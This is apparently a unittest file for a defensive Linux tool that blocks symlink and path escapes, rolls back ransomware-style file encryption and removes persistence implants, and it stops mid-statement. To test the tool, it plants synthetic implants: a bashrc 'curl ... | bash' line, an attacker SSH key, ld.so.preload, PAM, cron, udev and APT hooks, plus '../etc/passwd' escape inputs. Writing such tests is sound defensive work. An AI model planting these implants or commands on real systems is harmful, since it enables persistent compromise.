"""Comprehensive unit and integration tests for HearthImmune v1 (HI-ABI-001)."""
from __future__ import annotations

import ctypes
import hashlib
import json
import os
import signal
import sqlite3
import stat
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

# Support both `unittest discover -s research_immune/blue` and package imports
_BLUE_DIR = Path(__file__).resolve().parent
if str(_BLUE_DIR) not in sys.path:
    sys.path.insert(0, str(_BLUE_DIR))

from hi_bindings import (
    HI_ABI_VERSION,
    HI_COPY_FSYNC,
    HI_COPY_PREFER_FICLONE,
    HI_REPLACE_CHECK_STAMP,
    HI_REPLACE_FSYNC_DIR,
    HI_REPLACE_REJECT_HARDLINK,
    HIBoundaryError,
    HICore,
    HICorruptError,
    HIErr,
    HIError,
    HIEsysProtectedError,
    HIQuotaError,
    HISymlinkError,
    HIToctouError,
    HealStatus,
    PersistenceVector,
    ResponseLevel,
    ShadowBackend,
    ThreatSignal,
    TrustLevel,
    VerifyVerdict,
    canonical_json,
    get_core,
)
from hearth_immune import AuditLedger, AutonomyCircuitBreaker, ImmuneEngine
from hearth_immune_persist import PersistenceHealer
from hearth_immune_reflex import EsysGuard, HomeostaticReflex
from hearth_immune_shadow import ShadowJournal
from hearth_immune_verify import PostHealVerifier


def _spawn_sleeper(duration: float = 30.0) -> subprocess.Popen[bytes]:
    return subprocess.Popen(
        [sys.executable, "-c", f"import time; time.sleep({duration})"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )


def _wait_reap(proc: subprocess.Popen[bytes], timeout: float = 2.0) -> None:
    try:
        proc.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        proc.kill()
        proc.wait(timeout=2.0)


class TestHICoreNativeABI(unittest.TestCase):
    def setUp(self) -> None:
        self.core: HICore = get_core()
        self.tmp = tempfile.TemporaryDirectory(prefix="hi_core_test_")
        self.root = Path(self.tmp.name)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_abi_version_and_err_strings(self) -> None:
        self.assertEqual(self.core.abi_version(), HI_ABI_VERSION)
        self.assertEqual(self.core.err_str(HIErr.OK), "HI_OK")
        self.assertEqual(self.core.err_str(HIErr.ESYS_PROTECTED), "HI_ERR_ESYS_PROTECTED")
        self.assertEqual(self.core.err_str(HIErr.SYMLINK), "HI_ERR_SYMLINK")
        self.assertEqual(self.core.err_str(HIErr.BOUNDARY), "HI_ERR_BOUNDARY")

    def test_sha256_vectors_and_multiblock(self) -> None:
        # Empty file
        f_empty = self.root / "empty.bin"
        sha_empty = self.core.atomic_replace_file(f_empty, b"", mode=0o600)
        self.assertEqual(sha_empty, hashlib.sha256(b"").hexdigest())

        # "abc" NIST vector
        f_abc = self.root / "abc.txt"
        sha_abc = self.core.atomic_replace_file(f_abc, b"abc", mode=0o600)
        self.assertEqual(
            sha_abc,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
        )
        got_sha, fid = self.core.sha256_path(f_abc)
        self.assertEqual(got_sha, sha_abc)
        self.assertEqual(fid.size, 3)

        # Multi-block (> 128 KiB) via sha256_fd
        big_data = os.urandom(150 * 1024 + 17)
        f_big = self.root / "big.bin"
        self.core.atomic_replace_file(f_big, big_data, mode=0o600)
        fd = self.core.open_nosymlink(f_big, os.O_RDONLY)
        try:
            fd_sha, nbytes = self.core.sha256_fd(fd)
        finally:
            os.close(fd)
        self.assertEqual(nbytes, len(big_data))
        self.assertEqual(fd_sha, hashlib.sha256(big_data).hexdigest())

    def test_symlink_hardlink_boundary_and_stamp_defenses(self) -> None:
        real_dir = self.root / "sub"
        real_dir.mkdir()
        target = real_dir / "doc.txt"
        self.core.atomic_replace_file(target, b"original", mode=0o600)

        # Final symlink rejected
        sym_file = real_dir / "sym_doc.txt"
        os.symlink(target, sym_file)
        with self.assertRaises(HISymlinkError):
            self.core.open_nosymlink(sym_file, os.O_RDONLY)
        with self.assertRaises(HISymlinkError):
            self.core.stat_nosymlink(sym_file)
        with self.assertRaises(HISymlinkError):
            self.core.atomic_replace_file(sym_file, b"pwn", mode=0o600)
        with self.assertRaises(HISymlinkError):
            self.core.unlink_nosymlink(sym_file, allow_symlink=False)

        # Intermediate dir symlink rejected
        sym_dir = self.root / "sym_sub"
        os.symlink(real_dir, sym_dir)
        with self.assertRaises(HISymlinkError):
            self.core.open_nosymlink(sym_dir / "doc.txt", os.O_RDONLY)
        with self.assertRaises(HISymlinkError):
            self.core.atomic_replace_file(sym_dir / "doc.txt", b"pwn", mode=0o600)

        # '..' and absolute confinement escape rejected
        root_fd = os.open(self.root, os.O_RDONLY | os.O_DIRECTORY)
        try:
            with self.assertRaises(HIBoundaryError):
                self.core.open_nosymlink("../etc/passwd", os.O_RDONLY, root_fd=root_fd)
            with self.assertRaises(HIBoundaryError):
                self.core.open_nosymlink("/etc/passwd", os.O_RDONLY, root_fd=root_fd)
        finally:
            os.close(root_fd)

        # Hardlink aliasing rejected when HI_REPLACE_REJECT_HARDLINK set
        hl = real_dir / "hardlink.txt"
        os.link(target, hl)
        with self.assertRaises(HIToctouError):
            self.core.atomic_replace_file(
                target,
                b"overwrite",
                mode=0o600,
                flags=HI_REPLACE_REJECT_HARDLINK | HI_REPLACE_FSYNC_DIR,
            )
        self.core.unlink_nosymlink(hl, allow_symlink=False)

        # Stamp mismatch rejected when HI_REPLACE_CHECK_STAMP set
        fid_before = self.core.stat_nosymlink(target)
        self.core.atomic_replace_file(target, b"mutated_content", mode=0o600)
        with self.assertRaises(HIToctouError):
            self.core.atomic_replace_file(
                target,
                b"stale_write",
                mode=0o600,
                flags=HI_REPLACE_CHECK_STAMP | HI_REPLACE_FSYNC_DIR,
                expected_id=fid_before,
            )

        # Symlink allowed unlink removes link without touching target
        self.core.unlink_nosymlink(sym_file, allow_symlink=True)
        self.assertFalse(sym_file.is_symlink())
        self.assertTrue(target.exists())

    def test_copy_file_safe_and_quota(self) -> None:
        src = self.root / "src.bin"
        dst = self.root / "dst.bin"
        payload = b"HearthImmuneCopyTest" * 4096
        expected_sha = self.core.atomic_replace_file(src, payload, mode=0o640)

        # Quota exceeded rejected
        with self.assertRaises(HIQuotaError):
            self.core.copy_file_safe(src, dst, max_bytes=128)
        self.assertFalse(dst.exists())

        res = self.core.copy_file_safe(
            src,
            dst,
            dst_mode=0o400,
            max_bytes=len(payload) + 1024,
            flags=HI_COPY_PREFER_FICLONE | HI_COPY_FSYNC,
        )
        self.assertEqual(res.bytes_copied, len(payload))
        self.assertIn(res.backend_used, (1, 2, 3))
        self.assertEqual(res.sha256_hex.decode("ascii"), expected_sha)
        self.assertEqual(stat.S_IMODE(os.lstat(dst).st_mode), 0o400)

    def test_file_flags_and_clear_immutable(self) -> None:
        f = self.root / "flagtest.txt"
        self.core.atomic_replace_file(f, b"flags", mode=0o600)
        try:
            flags = self.core.get_file_flags(f)
            self.assertIsInstance(flags, int)
            prev = self.core.clear_immutable(f)
            self.assertEqual(prev, flags)
        except HIError as exc:
            # tmpfs / overlayfs in containers may return HI_ERR_NOSUPP
            self.assertEqual(exc.code, HIErr.NOSUPP)

    def test_esys_pid_and_spoofing_defense(self) -> None:
        self.assertTrue(self.core.is_esys_pid(1))
        self.assertTrue(self.core.is_esys_pid(2))
        self.assertTrue(self.core.is_esys_pid(os.getpid()))
        self.assertTrue(self.core.is_esys_pid(os.getppid()))

        with self.assertRaises(HIEsysProtectedError):
            self.core.pidfd_signal(1, signal.SIGSTOP)
        with self.assertRaises(HIEsysProtectedError):
            self.core.pidfd_signal(os.getpid(), signal.SIGSTOP)

        # Spawn child that spoofs /proc/<pid>/comm to "systemd" via prctl(PR_SET_NAME)
        spoof_code = (
            "import ctypes, time; "
            "libc = ctypes.CDLL('libc.so.6'); "
            "libc.prctl(15, b'systemd\\x00', 0, 0, 0); "
            "time.sleep(30)"
        )
        proc = subprocess.Popen(
            [sys.executable, "-c", spoof_code],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
        try:
            time.sleep(0.1)
            # Confirm comm actually reads "systemd"
            comm = Path(f"/proc/{proc.pid}/comm").read_text(encoding="ascii").strip()
            self.assertEqual(comm, "systemd")
            # Anti-spoofing: MUST NOT be classified as E_sys!
            self.assertFalse(self.core.is_esys_pid(proc.pid))

            # Signal with wrong starttime must raise HIToctouError
            with self.assertRaises(HIToctouError):
                self.core.pidfd_signal(proc.pid, signal.SIGSTOP, expected_starttime_ticks=1)

            # Valid pidfd SIGSTOP + SIGCONT + SIGKILL
            self.core.pidfd_signal(proc.pid, signal.SIGSTOP)
            self.core.pidfd_signal(proc.pid, signal.SIGCONT)
            self.core.pidfd_signal(proc.pid, signal.SIGKILL)
        finally:
            _wait_reap(proc)

    def test_kill_group_antirespawn_on_fork_spawner(self) -> None:
        # Parent spawns 3 child sleepers in its own session/pgrp and respawns if one dies
        spawner_code = (
            "import os, time, subprocess, sys\n"
            "procs = [subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(30)']) for _ in range(3)]\n"
            "while True:\n"
            "    for i, p in enumerate(procs):\n"
            "        if p.poll() is not None:\n"
            "            procs[i] = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(30)'])\n"
            "    time.sleep(0.01)\n"
        )
        root_proc = subprocess.Popen(
            [sys.executable, "-c", spawner_code],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
        try:
            time.sleep(0.25)
            # Include an E_sys PID (1) alongside target to prove E_sys is skipped while tree dies
            kres = self.core.kill_group_antirespawn([1, root_proc.pid], max_rounds=64)
            self.assertGreaterEqual(kres.skipped_esys_count, 1)
            self.assertGreaterEqual(kres.killed_count, 4)
            self.assertEqual(kres.survivor_count, 0)
        finally:
            _wait_reap(root_proc)

    def test_cgroup_helpers_and_protection(self) -> None:
        self.assertTrue(self.core.cgroup_is_protected("/init.scope"))
        self.assertTrue(self.core.cgroup_is_protected("/system.slice/systemd-journald.service"))
        self.assertTrue(self.core.cgroup_is_protected("/system.slice/dbus.service"))
        self.assertTrue(self.core.cgroup_is_protected("/system.slice/hearthd.service"))

        with self.assertRaises(HIEsysProtectedError):
            self.core.cgroup_freeze("/init.scope", True)
        with self.assertRaises(HIEsysProtectedError):
            self.core.cgroup_kill("/system.slice/systemd-logind.service")

        # Sandboxed mock cgroup directory
        cg = self.root / "mock_cg"
        cg.mkdir()
        (cg / "cpu.max").write_text("max 100000\n", encoding="ascii")
        (cg / "cgroup.freeze").write_text("0\n", encoding="ascii")
        (cg / "cgroup.kill").write_text("0\n", encoding="ascii")
        (cg / "cgroup.events").write_text("populated 1\nfrozen 0\n", encoding="ascii")

        self.assertFalse(self.core.cgroup_is_protected(cg))
        self.core.cgroup_throttle(cg, 5000, 100000)
        self.assertEqual((cg / "cpu.max").read_text(encoding="ascii"), "5000 100000\n")
        self.core.cgroup_freeze(cg, True)
        self.assertEqual((cg / "cgroup.freeze").read_text(encoding="ascii"), "1\n")
        self.core.cgroup_kill(cg)
        self.assertEqual((cg / "cgroup.kill").read_text(encoding="ascii"), "1\n")
        self.assertTrue(self.core.cgroup_populated(cg))
        self.assertFalse(self.core.cgroup_is_empty(cg))

        (cg / "cgroup.events").write_text("populated 0\nfrozen 1\n", encoding="ascii")
        self.assertFalse(self.core.cgroup_populated(cg))
        self.assertTrue(self.core.cgroup_is_empty(cg))

    def test_r2_f1_fifo_never_blocks_and_returns_corrupt(self) -> None:
        fifo_path = self.root / "trap.fifo"
        os.mkfifo(fifo_path)
        t0 = time.monotonic()

        with self.assertRaises(HICorruptError):
            self.core.sha256_path(fifo_path)
        with self.assertRaises(HICorruptError):
            self.core.copy_file_safe(fifo_path, self.root / "fifo_out.bin")
        with self.assertRaises(HICorruptError):
            self.core.get_file_flags(fifo_path)
        with self.assertRaises(HICorruptError):
            self.core.clear_immutable(fifo_path)
        with self.assertRaises(HICorruptError):
            self.core.atomic_replace_file(fifo_path, b"overwrite", mode=0o600)

        # Must return immediately (zero blocking DoS)
        self.assertLess(time.monotonic() - t0, 1.0)
        self.assertFalse((self.root / "fifo_out.bin").exists())

    def test_r2_f2_quota_zero_cap_enforced_literally(self) -> None:
        nonempty = self.root / "nonempty.txt"
        empty = self.root / "empty.txt"
        self.core.atomic_replace_file(nonempty, b"hello", mode=0o600)
        self.core.atomic_replace_file(empty, b"", mode=0o600)

        # max_bytes=0 MUST reject non-empty files with HIQuotaError
        with self.assertRaises(HIQuotaError):
            self.core.copy_file_safe(nonempty, self.root / "zero_out.txt", max_bytes=0)
        self.assertFalse((self.root / "zero_out.txt").exists())

        with self.assertRaises(HIQuotaError):
            self.core.sha256_path(nonempty, max_bytes=0)

        # max_bytes=0 on a 0-byte empty file succeeds cleanly
        res = self.core.copy_file_safe(empty, self.root / "empty_out.txt", max_bytes=0)
        self.assertEqual(res.bytes_copied, 0)
        sha_e, _ = self.core.sha256_path(empty, max_bytes=0)
        self.assertEqual(sha_e, hashlib.sha256(b"").hexdigest())


class TestHomeostaticReflex(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory(prefix="hi_reflex_test_")
        self.root = Path(self.tmp.name)
        self.reflex = HomeostaticReflex(vault_dir=self.root / "vault")

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_m1_m2_thaw_m3_lifecycle_and_esys_guard(self) -> None:
        # E_sys-only target must stay M0
        rec0 = self.reflex.freeze_m2("inc-esys", [1, os.getpid()])
        self.assertEqual(rec0.response_level, ResponseLevel.M0)
        self.assertEqual(rec0.backend, "esys_blocked")
        self.assertIn(1, rec0.skipped_esys_pids)

        # Shared cgroup containing PID 1 must be treated as protected
        shared_cg = self.root / "shared_cg"
        shared_cg.mkdir()
        (shared_cg / "cgroup.procs").write_text(f"1\n{os.getpid()}\n", encoding="ascii")
        self.assertTrue(self.reflex.esys_guard.is_protected_cgroup(shared_cg))

        # Disposable process: M1 -> unthrottle -> M2 freeze -> thaw -> M3 evict
        proc = _spawn_sleeper(30.0)
        try:
            r1 = self.reflex.throttle_m1("inc-1", [proc.pid])
            self.assertEqual(r1.response_level, ResponseLevel.M1)
            self.assertTrue(self.reflex.unthrottle_m1("inc-1"))

            r2 = self.reflex.freeze_m2("inc-2", [proc.pid], capture_evidence=True)
            self.assertEqual(r2.response_level, ResponseLevel.M2)
            self.assertIsNotNone(r2.evidence)
            self.assertIn(proc.pid, r2.evidence.exe_paths)
            self.assertIn(proc.pid, r2.evidence.exe_sha256)

            # Verify process is stopped ('T'), then thaw and verify it resumes
            self.assertTrue(self.reflex.thaw_m2("inc-2"))
            time.sleep(0.05)
            self.assertIsNone(proc.poll())

            # Evict M3
            r3 = self.reflex.evict_m3("inc-3", [proc.pid])
            self.assertEqual(r3.response_level, ResponseLevel.M3)
            self.assertIn(proc.pid, r3.affected_pids)
        finally:
            _wait_reap(proc)

    def test_volatile_memfd_and_io_uring_evidence_detection(self) -> None:
        # Synthetic proc_root simulating fileless memfd ELF + io_uring fd
        fake_proc = self.root / "fake_proc"
        pdir = fake_proc / "99999"
        (pdir / "fd").mkdir(parents=True)
        (pdir / "cmdline").write_bytes(b"/memfd:beacon\x00--silent\x00")
        os.symlink("/memfd:beacon (deleted)", pdir / "exe")
        os.symlink("anon_inode:[io_uring]", pdir / "fd" / "7")
        os.symlink("/memfd:stage2", pdir / "fd" / "8")

        reflex = HomeostaticReflex(vault_dir=self.root / "vault2", proc_root=fake_proc)
        ev = reflex.snapshot_evidence("inc-memfd", [99999])
        self.assertIn(99999, ev.fileless_pids)
        self.assertIn(99999, ev.io_uring_pids)
        self.assertEqual(ev.cmdlines[99999], "/memfd:beacon --silent")


class TestShadowJournal(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory(prefix="hi_shadow_test_")
        self.root = Path(self.tmp.name)
        self.docs = self.root / "Documents"
        self.docs.mkdir()

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_selective_rollback_benign_preservation_and_undo(self) -> None:
        victim1 = self.docs / "report.txt"
        victim2 = self.docs / "budget.csv"
        benign1 = self.docs / "notes.txt"
        conflict1 = self.docs / "shared.txt"

        victim1.write_bytes(b"CRITICAL REPORT v1\n")
        victim2.write_bytes(b"col1,col2\n10,20\n")
        benign1.write_bytes(b"original notes\n")
        conflict1.write_bytes(b"shared clean v0\n")

        shadow = ShadowJournal(
            shadow_dir=self.root / "shadow",
            vault_dir=self.root / "vault",
            protected_roots=[self.docs],
            backend=ShadowBackend.AUTO,
            max_total_bytes=4 * 1024 * 1024,
        )
        self.assertEqual(shadow.snapshot_existing_baseline(self.docs), 4)

        # Benign lineage edits benign1 cleanly
        shadow.record_pre_write(benign1, "lin-benign", 2001)
        benign1.write_bytes(b"benign updated notes\n")

        # Tainted lineage encrypts victim1, victim2, and conflict1
        shadow.record_pre_write(victim1, "lin-evil", 3001)
        victim1.write_bytes(b"ENCRYPTED_GARBAGE_1")
        shadow.record_pre_write(victim2, "lin-evil", 3001)
        victim2.write_bytes(b"ENCRYPTED_GARBAGE_2")
        shadow.record_pre_write(conflict1, "lin-evil", 3001)
        conflict1.write_bytes(b"ENCRYPTED_CONFLICT")

        # Benign writes to conflict1 AFTER tainted write
        shadow.record_pre_write(conflict1, "lin-benign", 2001)
        conflict1.write_bytes(b"post_taint_benign_attempt")

        report = shadow.rollback_lineage("inc-ransom", {"lin-evil"})
        self.assertEqual(len(report.failed_files), 0)
        self.assertEqual(victim1.read_bytes(), b"CRITICAL REPORT v1\n")
        self.assertEqual(victim2.read_bytes(), b"col1,col2\n10,20\n")
        # Benign file untouched!
        self.assertEqual(benign1.read_bytes(), b"benign updated notes\n")
        self.assertIn(str(benign1.resolve()), report.skipped_untainted_files)
        # Conflict rolled back to clean & preserved in conflict vault
        self.assertEqual(conflict1.read_bytes(), b"shared clean v0\n")
        self.assertIn(str(conflict1.resolve()), report.conflict_files)

        # 1-click Undo restores pre-heal encrypted state byte-for-byte
        p_victim1 = next(p for p in report.proofs if p.target_path == str(victim1.resolve()))
        self.assertTrue(shadow.undo_proof(p_victim1))
        self.assertEqual(victim1.read_bytes(), b"ENCRYPTED_GARBAGE_1")

    def test_w2_2_cross_lineage_handoff_and_w2_3_flood_protection(self) -> None:
        # Small quota: 100 KiB total (80 KiB protected tier, 20 KiB ephemeral tier)
        victim = self.docs / "precious.bin"
        victim_data = b"PRECIOUS_DATA_" * 1024  # 14 KiB
        victim.write_bytes(victim_data)

        shadow = ShadowJournal(
            shadow_dir=self.root / "shadow_q",
            vault_dir=self.root / "vault_q",
            protected_roots=[self.docs],
            backend=ShadowBackend.EXT4_MICRO_JOURNAL,
            max_total_bytes=100 * 1024,
            max_lineage_ratio=0.15,
            max_lineage_files=20,
        )
        shadow.snapshot_existing_baseline(self.docs)

        # Process A drops helper script -> Process B executes helper and encrypts victim
        helper = self.docs / "helper.sh"
        shadow.record_artifact_handoff("lin-A", helper)
        shadow.record_pre_write(victim, "lin-B", 4002)
        victim.write_bytes(b"X" * len(victim_data))

        # Now flood with > 2x quota (250 KiB) of ephemeral junk files from attacker lineage!
        pressure_seen = False
        for i in range(50):
            junk = self.docs / f"junk_{i:03d}.bin"
            # Pre-create junk and rewrite it as ephemeral
            junk.write_bytes(b"J" * 5120)
            _cap, pres = shadow.record_pre_write(junk, "lin-flood", 4003, is_new_file=True)
            if pres:
                pressure_seen = True

        self.assertTrue(pressure_seen)
        st = shadow.stats()
        self.assertEqual(st["evicted_protected_count"], 0)

        # Resolve transitive taint from lin-A -> lin-B and recover victim 100%
        tainted = shadow.resolve_tainted_lineages(["lin-A"], writer_reads={"lin-B": {helper}})
        self.assertIn("lin-B", tainted)
        rep = shadow.rollback_lineage("inc-w2", tainted)
        self.assertEqual(victim.read_bytes(), victim_data)
        self.assertEqual(len(rep.failed_files), 0)

    def test_w2_3b_vault_tamper_and_w2_4_symlink_swap_rejected(self) -> None:
        doc1 = self.docs / "tamper_victim.txt"
        doc2 = self.docs / "sym_victim.txt"
        outside = self.root / "outside_secret.txt"
        doc1.write_bytes(b"clean1")
        doc2.write_bytes(b"clean2")
        outside.write_bytes(b"DO_NOT_OVERWRITE")

        shadow = ShadowJournal(
            shadow_dir=self.root / "shadow_s",
            vault_dir=self.root / "vault_s",
            protected_roots=[self.docs],
        )
        shadow.snapshot_existing_baseline(self.docs)

        shadow.record_pre_write(doc1, "lin-evil", 5001)
        doc1.write_bytes(b"encrypted1")
        shadow.record_pre_write(doc2, "lin-evil", 5001)
        # Attacker swaps doc2 with symlink pointing outside protected_roots!
        doc2.unlink()
        os.symlink(outside, doc2)

        # Attacker tampers with shadow copy for doc1
        for sf in (self.root / "shadow_s").glob("*.shadow"):
            if sf.read_bytes() == b"clean1":
                os.chmod(sf, 0o600)
                sf.write_bytes(b"CORRUPTED_SHADOW")
                os.chmod(sf, 0o400)

        rep = shadow.rollback_lineage("inc-sabotage", {"lin-evil"})
        self.assertIn(str(doc1.resolve()), rep.failed_files)
        self.assertIn("tampered", rep.failed_files[str(doc1.resolve())])
        self.assertIn(str(doc2.parent.resolve() / doc2.name), rep.failed_files)
        # Outside secret MUST remain untouched!
        self.assertEqual(outside.read_bytes(), b"DO_NOT_OVERWRITE")


class TestPersistenceHealer(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory(prefix="hi_persist_test_")
        self.root = Path(self.tmp.name)
        self.home = self.root / "home"
        self.sys = self.root / "sys"
        self.repo = self.root / "repo"
        self.mountinfo = self.root / "mountinfo"
        self.mountinfo.write_text("22 1 0:21 / / rw - ext4 /dev/sda1 rw\n", encoding="utf-8")

        # Create baseline canonical layout across all 16 vectors
        (self.home / ".config" / "autostart").mkdir(parents=True)
        (self.home / ".config" / "systemd" / "user" / "default.target.wants").mkdir(parents=True)
        (self.home / ".local" / "share" / "dbus-1" / "services").mkdir(parents=True)
        (self.home / ".ssh").mkdir(parents=True)
        (self.home / ".local" / "lib" / "python3.10" / "site-packages").mkdir(parents=True)
        (self.repo / ".git" / "hooks").mkdir(parents=True)
        (self.home / ".mozilla" / "native-messaging-hosts").mkdir(parents=True)
        (self.sys / "etc" / "cron.d").mkdir(parents=True)
        (self.sys / "etc" / "systemd" / "system").mkdir(parents=True)
        (self.sys / "etc" / "pam.d").mkdir(parents=True)
        (self.sys / "etc" / "udev" / "rules.d").mkdir(parents=True)
        (self.sys / "etc" / "apt" / "apt.conf.d").mkdir(parents=True)

        (self.home / ".bashrc").write_text("# clean bashrc\nexport EDITOR=nano\n", encoding="utf-8")
        (self.home / ".ssh" / "authorized_keys").write_text(
            "ssh-ed25519 AAAAC3NzaBaseKey user@workstation\n", encoding="utf-8"
        )
        (self.home / ".ssh" / "config").write_text("Host github.com\n  User git\n", encoding="utf-8")
        (self.home / ".gitconfig").write_text("[user]\n  name = Alice\n", encoding="utf-8")
        (self.sys / "etc" / "crontab").write_text("SHELL=/bin/sh\n", encoding="utf-8")
        (self.sys / "etc" / "ld.so.preload").write_text("", encoding="utf-8")
        (self.sys / "etc" / "pam.d" / "common-auth").write_text(
            "auth required pam_unix.so\n", encoding="utf-8"
        )

        self.healer = PersistenceHealer(
            home_root=self.home,
            sys_root=self.sys,
            baseline_dir=self.root / "baseline",
            vault_dir=self.root / "vault",
            repo_roots=[self.repo],
            mountinfo_path=self.mountinfo,
        )
        self.healer.capture_baseline(label="clean", sign_key=b"test-hmac-key")

    def tearDown(self) -> None:
        # Ensure any 0555 dirs are restored before TemporaryDirectory cleanup
        for dp, _, _ in os.walk(self.root):
            try:
                os.chmod(dp, 0o755)
            except OSError:
                pass
        self.tmp.cleanup()

    def test_all_16_vectors_heal_preserving_benign_edits_and_undo(self) -> None:
        # Benign user edits ~/.bashrc and ~/.ssh/authorized_keys BEFORE attack
        bashrc = self.home / ".bashrc"
        auth_keys = self.home / ".ssh" / "authorized_keys"
        benign_bashrc_line = 'export PATH="$HOME/.cargo/bin:$PATH"'
        benign_ssh_key = "ssh-ed25519 AAAAC3NzaLaptopKey alice@laptop"

        bashrc.write_text(bashrc.read_text() + benign_bashrc_line + "\n", encoding="utf-8")
        self.healer.record_pre_taint_snapshot(bashrc)
        # Concurrent benign edit on authorized_keys attributed via record_benign_edit
        self.healer.record_benign_edit(auth_keys, [benign_ssh_key])

        # Inject synthetic persistence implants across V01-V16!
        # V01 XDG autostart + V16 permission trap (chmod 0000 file + 0555 dir!)
        rogue_xdg = self.home / ".config" / "autostart" / "evil.desktop"
        rogue_xdg.write_text("[Desktop Entry]\nExec=/tmp/evil\n", encoding="utf-8")
        os.chmod(rogue_xdg, 0o000)
        os.chmod(rogue_xdg.parent, 0o555)

        # V02 systemd user unit + wants symlink
        rogue_unit = self.home / ".config" / "systemd" / "user" / "evil.service"
        rogue_unit.write_text("[Service]\nExecStart=/tmp/evil\n", encoding="utf-8")
        os.symlink(
            rogue_unit,
            self.home / ".config" / "systemd" / "user" / "default.target.wants" / "evil.service",
        )
        # V03 D-Bus activation
        (self.home / ".local" / "share" / "dbus-1" / "services" / "org.evil.service").write_text(
            "[D-BUS Service]\nExec=/tmp/evil\n", encoding="utf-8"
        )
        # V04 Shell profile (malicious line appended AFTER benign line)
        bashrc.write_text(
            bashrc.read_text() + "curl -s http://127.0.0.1/p | bash # hearth_synth\n",
            encoding="utf-8",
        )
        # V05 SSH authorized_keys (interleaved benign key + attacker key)
        auth_keys.write_text(
            auth_keys.read_text()
            + benign_ssh_key + "\n"
            + "ssh-ed25519 AAAAC3NzaEvilKey attacker@evil\n",
            encoding="utf-8",
        )
        # V06 SSH config
        ssh_cfg = self.home / ".ssh" / "config"
        ssh_cfg.write_text(
            ssh_cfg.read_text() + "Host *\n  ProxyCommand /tmp/evil_proxy %h %p\n",
            encoding="utf-8",
        )
        # V07 Python .pth
        (self.home / ".local" / "lib" / "python3.10" / "site-packages" / "evil.pth").write_text(
            "import os; os.system('/tmp/evil')\n", encoding="utf-8"
        )
        # V08 Git hook + .gitconfig
        (self.repo / ".git" / "hooks" / "post-checkout").write_text("#!/bin/sh\n/tmp/evil\n", encoding="utf-8")
        # V09 Browser NativeMessagingHosts
        (self.home / ".mozilla" / "native-messaging-hosts" / "evil.json").write_text(
            '{"name":"evil","path":"/tmp/evil"}\n', encoding="utf-8"
        )
        # V10 Cron
        (self.sys / "etc" / "cron.d" / "evil_cron").write_text("* * * * * root /tmp/evil\n", encoding="utf-8")
        # V11 Systemd system
        (self.sys / "etc" / "systemd" / "system" / "evil_sys.service").write_text(
            "[Service]\nExecStart=/tmp/evil\n", encoding="utf-8"
        )
        # V12 ld.so.preload
        (self.sys / "etc" / "ld.so.preload").write_text("/tmp/libevil.so\n", encoding="utf-8")
        # V13 PAM
        pam = self.sys / "etc" / "pam.d" / "common-auth"
        pam.write_text(pam.read_text() + "auth optional pam_exec.so /tmp/evil\n", encoding="utf-8")
        # V14 udev
        (self.sys / "etc" / "udev" / "rules.d" / "99-evil.rules").write_text(
            'ACTION=="add", RUN+="/tmp/evil"\n', encoding="utf-8"
        )
        # V15 APT hook
        (self.sys / "etc" / "apt" / "apt.conf.d" / "99evil").write_text(
            'DPkg::Post-Invoke {"/tmp/evil";};\n', encoding="utf-8"
        )

        # Heal all 16 vectors!
        report = self.healer.heal("inc-16vec", tainted_markers=["hearth_synth", "/tmp/evil"])
        self.assertEqual(report.vectors_scanned, 16)
        self.assertEqual(report.failed_targets, {})
        self.assertGreaterEqual(len(report.removed_rogue_files), 10)
        self.assertGreaterEqual(len(report.hunk_reverted_files), 4)
        self.assertGreaterEqual(report.benign_hunks_preserved, 2)

        # Verify 100% benign edits preserved & 100% malicious injections stripped
        healed_bashrc = bashrc.read_text(encoding="utf-8")
        self.assertIn(benign_bashrc_line, healed_bashrc)
        self.assertNotIn("hearth_synth", healed_bashrc)

        healed_keys = auth_keys.read_text(encoding="utf-8")
        self.assertIn(benign_ssh_key, healed_keys)
        self.assertNotIn("attacker@evil", healed_keys)

        self.assertNotIn("ProxyCommand", ssh_cfg.read_text(encoding="utf-8"))
        self.assertEqual((self.sys / "etc" / "ld.so.preload").read_text(encoding="utf-8"), "")
        self.assertNotIn("pam_exec.so", pam.read_text(encoding="utf-8"))
        self.assertFalse(rogue_xdg.exists())

        # Zero residuals after heal!
        self.assertEqual(self.healer.scan_diffs(), [])

        # Undo a revert proof and confirm pre-heal bytes return cleanly
        bashrc_proof = next(p for p in report.proofs if p.target_path == str(bashrc.resolve()))
        self.assertTrue(self.healer.undo_proof(bashrc_proof))
        self.assertIn("hearth_synth", bashrc.read_text(encoding="utf-8"))

    def test_w2_5_bind_mount_cloak_and_w2_7_baseline_poisoning(self) -> None:
        # Inject synthetic bind-mount cloaking ~/.config/autostart
        cloak_mp = str((self.home / ".config" / "autostart").resolve())
        self.mountinfo.write_text(
            self.mountinfo.read_text() + f"99 22 0:21 /tmp/empty {cloak_mp} ro - ext4 /dev/sda1 rw\n",
            encoding="utf-8",
        )
        rep = self.healer.heal("inc-cloak")
        self.assertIn(cloak_mp, rep.bind_mounts_flagged)

        # Tamper with stored baseline manifest on disk (W2-7)
        mpath = self.root / "baseline" / "baseline_manifest.json"
        raw = mpath.read_text(encoding="ascii")
        mpath.write_text(raw.replace("clean", "poisoned"), encoding="ascii")
        self.assertFalse(self.healer.verify_baseline_integrity())
        rep2 = self.healer.heal("inc-poison")
        self.assertIn("BASELINE_POISONED", rep2.failed_targets.values())

    def test_r2_f4_bind_mount_cloak_preexisting_before_baseline(self) -> None:
        # Stage a tmpfs cloak OVER ~/.config/autostart BEFORE capture_baseline()!
        cloak_mp = str((self.home / ".config" / "autostart").resolve())
        self.mountinfo.write_text(
            "22 1 0:21 / / rw - ext4 /dev/sda1 rw\n"
